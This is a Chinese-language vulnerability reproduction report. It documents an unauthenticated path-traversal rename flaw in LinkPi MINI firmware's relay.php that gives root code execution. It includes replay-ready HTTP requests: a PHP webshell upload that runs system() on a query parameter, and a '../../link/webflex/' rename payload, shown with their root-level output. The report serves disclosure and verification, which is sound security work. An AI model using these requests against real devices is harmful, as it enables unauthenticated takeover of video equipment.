# VULN-relay-updaterecordfilesname-traversal-rce —— LinkPi MINI 20260930 `relay.php` `Root::updateRecordFilesName` 目录重命名穿越（U 盘目录移到 webroot → PHP webshell，root RCE）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi MINI（HiSilicon HI3516CV610，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:2ef676263a0810695bf1abf93047b45ce28a7f54bf4f46be5b46575f6d16c15f`）
- 组件：`/link/webflex/link/ctx/root.php` `Root::updateRecordFilesName()`（+ `createStorageFolder`、`uploadStorage.php` 辅助）
- 根因：
  - `Root::updateRecordFilesName()` 对 `newName` 未做 `resolveUsbPath()` 校验（`Root` 里唯一漏掉的方法），直接 `rename()` `/root/usb/<old>` → `/link/` 下的相对路径，`../../link/webflex/<x>` 可把 U 盘目录搬进 webroot。
  - `createStorageFolder` + `uploadStorage.php` 能把任意内容（含 PHP）放到 `/root/usb/<dir>/x.php`（该目录不在 webroot，不可执行）；之后被 rename 到 webflex 即执行。
- 触发：三步未认证：`POST /link/relay.php root/createStorageFolder` + `POST /link/upd/uploadStorage.php` 传 `x.php` → `POST /link/relay.php root/updateRecordFilesName` `newName=../../link/webflex/upr_<x>` → `GET /upr_<x>/x.php?c=id`。
- 可观察现象（实测）：
  - 对照：`/upr_<x>/x.php` 触发前 404；`/usb/upr_<x>/x.php` 404（不可执行）。
  - rename 返回 `重命名成功`；`GET /upr_6f98c870/x.php?c=id` 返回 `UPREN_RV-...|REMOTE=192.168.65.1|uid=0(root)`。
  - `/usb/` 列表不再含该目录（已移出 /root/usb）。
- 证据：`evidence/VULN-relay-updaterecordfilesname-traversal-rce.pcap`（102 帧，sha256 `abb0f4b8d02c4a2e1fb30cd93bfb50e2d4f17038c6f3fffc6d7237fcf1078219`）、`poc/VULN-relay-updaterecordfilesname-traversal-rce.py`、本报告
- 估计严重度：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）

## 2. 前置条件与边界

- 需要的配置：无。`/root/usb` 目录存在（镜像内存在，出厂即 `/files/`、`/usb/` 的 alias 目标；无 U 盘时 `is_dir('/root/usb')` 仍为真）。触发条件：能访问 Web 端口 80。
- 不需要会话、Digest 或任何凭据。
- 根因独立性：CVE-2026-155911 是 `delResFile` 的 `exec('rm ...')` 命令注入；`VULN-relay-saveconfigfile-filewrite-rce` 是 `saveConfigFile` 任意文件直写；`VULN-uploadres-traversal-rce` 是上传接口的穿越；本条是 `updateRecordFilesName` 的目录 rename 穿越（非写文件、非 exec）。
- 辅助步骤 `createStorageFolder`/`uploadStorage.php` 本身不越界（`uploadStorage` 拒绝 `..`、`/usb/*.php` 不执行）。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-mini-20260930.zip`（61,584,443 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/HI3516CV610/rootfs/rootfs-mini-20260930.zip`，
  Last-Modified 2026-10-10）
  - zip sha256：`9a2dbeab3fc7876ae4b152a8e6fbae49ade0c923e8c6f44f0eb218fe08580c05`
  - `rootfs.ubifs`（UBI 镜像，73,793,536 字节，卷号 119611130）sha256：`a1303a4506966d68ee98caaa8a2b6d244b097830b2828f7ff33d0a838adb6d9b`
  - 解包：`ubireader_extract_files -o extracted/rootfs unz/rootfs.ubifs`（ubi_reader 0.8.16，Python venv）；
    `tools/fix_perms.py` 按 UBIFS inode mode 还原权限位（dirs=286, files=1717, exec=794, links=1557；
    ubireader 在非 root 下提取为 0644）；`var/run/crond.reboot` 原 inode 000，chmod 644 供 docker build 读取。
  - Web 文件核对：`/link/webflex` 与 ENC1 / ENC1V3 20260930 逐字节一致（`diff -rq` 仅 ENC1V3 多一个 `mixer/` 目录）；
    `link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`，
    `link/webflex/link/upgrade.php` md5 `c780e735676a9e0c1e34fc9413516c4f`。
    `/link/shell` 与 ENC1V3 一致，仅 `init/chip.sh`（HI3516CV610 初始化）、新增 `uvc.sh` 及厂商残留的 `.swp` 文件不同。
    `/usr/nginx/conf` 与 ENC1V3 逐字节一致。
- **镜像**：`linkpi-mini:20260930`（完整镜像名带配置的 image_prefix）
  - digest：`sha256:2ef676263a0810695bf1abf93047b45ce28a7f54bf4f46be5b46575f6d16c15f`
  - `FROM scratch`，根为厂商 UBIFS rootfs 原样；ARM32 EABI5（musl，`/lib/ld-musl-arm.so.1`）用 `qemu-arm-static` 运行；
    `/hostbin/busybox`（arm64 静态）做入口与 healthcheck。
  - 启动：`docker run -itdP <image>`（仅发布 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）。
  - 厂商配置原样：`/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`（静态链接，不需要 LD_LIBRARY_PATH）；
    `/usr/nginx/sbin/nginx -p /usr/nginx`。
  - 实测：nginx/1.22.1 + nginx-http-flv-module **1.2.4**（stat XML 内 `<nginx_http_flv_version>1.2.4</...>`），
    `X-Powered-By: PHP/7.3.29`（比 ENC1V3 的 PHP 8.0.28 更旧），php-fpm 以 root（`-R`）运行。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测 `VERIFY_IMAGE: PASS`
    （/login.php -> HTTP 200，9132B，title LinkPi）。
- **与 ENC1 / ENC1V3 的差异**（迁移对照用）：
  1. 芯片 HI3516CV610（ENC1 为 HI3520DV400，ENC1V3 为 SS524V100）；rootfs 为 UBIFS；
  2. `/link/webflex`（全部 PHP）与 ENC1 / ENC1V3 字节一致 → Web 层条目的根因原样存在；
  3. **BusyBox v1.34.1**（ENC1 1.20.2；ENC1V3 1.31.1），`tar` 拒绝 symlink 成员；
  4. **PHP 7.3.29**（ENC1 / ENC1V3 为 8.0.28）且构建**缺 `uniqid()`**——`lph_login` 端点 fatal（500）；
  5. **没有 `/link/bin/Monitor`**（app.sh 的 `mk_mon_monitor` 在 HI3516CV610 上也返回空）→ `/RPC6`(7020) 无后端；
  6. `/etc/group` 里 gid 0 同时被命名为 `audio`（`audio:x:0:audio` 排在 root 之后），BusyBox `id` 显示
     `gid=0(audio) groups=0(audio)`（不是 gid 变了，是名字查找取到了 audio）；
  7. `service.json`：ndi/sls/frp/trans=false（ENC1V3 的 ndi/sls/frp 为 true）；无 PTZ/IT6630/Scriptor/mqtt/sls/gdb；
     新增 `uvc.sh`、`misc/capture.json`、`trans.json`。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh` / `app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无（镜像未改，不需要 docker exec / watcher）；触发产生的落盘都是漏洞自身效果。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_mini_20260930 linkpi-mini:20260930
PORT=$(docker port linkpi_mini_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
bash $KIT/scripts/repro-verify.sh poc/VULN-relay-updaterecordfilesname-traversal-rce.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-relay-updaterecordfilesname-traversal-rce \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 17 | `GET /upr_274f51a9/x.php` | 404 |  |
| 30 | `POST /link/relay.php` | 200 |  |
| 44 | `POST /link/upd/uploadStorage.php` | 200 |  |
| 57 | `GET /usb/upr_274f51a9/x.php?c=id` | 404 |  |
| 71 | `POST /link/relay.php` | 200 |  |
| 83 | `GET /upr_274f51a9/x.php?c=id` | 200 |  |
| 95 | `GET /usb/` | 200 |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-c22380e6c9b8b695b4cd8494
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=87d1c4f916eb18801ccacfba284fb216; path=/
Location: /login.php
```

### 第 2 步：对照：`GET /upr_<hex>/x.php` → 404

```http
GET /upr_274f51a9/x.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-c22380e6c9b8b695b4cd8494
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html; charset=UTF-8

File not found.
```

### 第 3 步：准备：`POST /link/relay.php` → `root/createStorageFolder` 建 `/root/usb/upr_<hex>`

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 80
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-c22380e6c9b8b695b4cd8494
Connection: close

{"url": "root/createStorageFolder", "data": {"dir": "", "name": "upr_274f51a9"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=642b6acf6cb1b3f58cf232436288a391; path=/

{
    "data": "",
    "status": "success",
    "msg": "创建成功"
}
```

### 第 4 步：上传：未认证 `POST /link/upd/uploadStorage.php`（multipart，写 `x.php` 到该目录）

```http
POST /link/upd/uploadStorage.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 435
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: multipart/form-data; boundary=----lptrav02096d4ed9af4f0bb2bc8c4f2bf94bd9
X-Repro-Nonce: RV-c22380e6c9b8b695b4cd8494
Connection: close

------lptrav02096d4ed9af4f0bb2bc8c4f2bf94bd9
Content-Disposition: form-data; name="path"

upr_274f51a9
------lptrav02096d4ed9af4f0bb2bc8c4f2bf94bd9
Content-Disposition: form-data; name="file"; filename="x.php"
Content-Type: application/octet-stream

<?php echo "UPREN_RV_c22380e6c9b8b695b4cd8494_274f51a9|REMOTE=" . $_SERVER["REMOTE_ADDR"] . "|"; system($_GET["c"] ?? "id"); ?>
------lptrav02096d4ed9af4f0bb2bc8c4f2bf94bd9--
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=e03f049c75cfab4d6eb5098802192221; path=/

{
    "data": "",
    "status": "success",
    "msg": "上传成功"
}
```

### 第 5 步：路径穿越重命名：`POST /link/relay.php` → `root/updateRecordFilesName`，`newName=../../link/webflex/upr_<hex>`

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 121
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-c22380e6c9b8b695b4cd8494
Connection: close

{"url": "root/updateRecordFilesName", "data": {"lastName": "upr_274f51a9", "newName": "../../link/webflex/upr_274f51a9"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=699e0695f4d65c6346a20a4602fd3ea1; path=/

{
    "data": "",
    "status": "success",
    "msg": "重命名成功"
}
```

### 第 6 步：读回：`GET /upr_<hex>/x.php?c=id` → 200，`uid=0(root)`

```http
GET /upr_274f51a9/x.php?c=id HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-c22380e6c9b8b695b4cd8494
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

UPREN_RV_c22380e6c9b8b695b4cd8494_274f51a9|REMOTE=192.168.65.1|uid=0(root) gid=0(audio) groups=0(audio)
```

### 第 7 步：`GET /usb/` → 200（目录已不在了：被移入 webflex）

```http
GET /usb/ HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-c22380e6c9b8b695b4cd8494
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

[
]
```

## 5. 判定依据（证据）

- `evidence/VULN-relay-updaterecordfilesname-traversal-rce.pcap`：**102 帧**；sha256 `abb0f4b8d02c4a2e1fb30cd93bfb50e2d4f17038c6f3fffc6d7237fcf1078219`
- nonce：`RV-c22380e6c9b8b695b4cd8494`（MANIFEST 同名；PCAP 原始字节出现 **8** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57121`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php redirects to /login.php (session gate exists): HTTP 302 Location='/login.php'` |
| PASS | `control: GET /upr_274f51a9/x.php is 404 before trigger: HTTP 404 body='File not found.'` |
| PASS | `setup: createStorageFolder + uploadStorage.php place /root/usb/upr_274f51a9/x.php: mkdir HTTP 200 body='{\n    "data": "",\n    "status": "success",\n    "msg": "创建成功"' ; upload HTTP 200 body='{\n    "data": "",\n    "status": "success",\n    "msg": "上传成功"'` |
| PASS | `control: GET /usb/upr_274f51a9/x.php -> 404 (not executable before the move): HTTP 404 body='File not found.'` |
| PASS | `trigger: POST /link/relay.php root/updateRecordFilesName newName='../../link/webflex/upr_274f51a9' -> 重命名成功: HTTP 200 body='{\n    "data": "",\n    "status": "success",\n    "msg": "重命名成功"\n}'` |
| PASS | `readback: GET /upr_274f51a9/x.php?c=id runs as root and echoes run marker: HTTP 200 body='UPREN_RV_c22380e6c9b8b695b4cd8494_274f51a9/REMOTE=192.168.65.1/uid=0(root) gid=0(audio) groups=0(audio)'` |
| PASS | `source: non-loopback client address (PHP REMOTE_ADDR via webshell): REMOTE_ADDR='192.168.65.1'` |
| PASS | `verify: /usb/ no longer lists upr_274f51a9 (directory moved out of /root/usb): HTTP 200 /usb/ body='[\r\n]'` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 真机有 U 盘/多分区时的挂载点差异。
- `newName` 落在 `/root/usb` 外但非 webroot 的其它后果（如移动 `/link/config` → DoS）。
- **扩展检索**：本轮是多 CVE/多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC1 同源交付（代码级分析、源码行号、完整同类列表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-relay-updaterecordfilesname-traversal-rce.md`
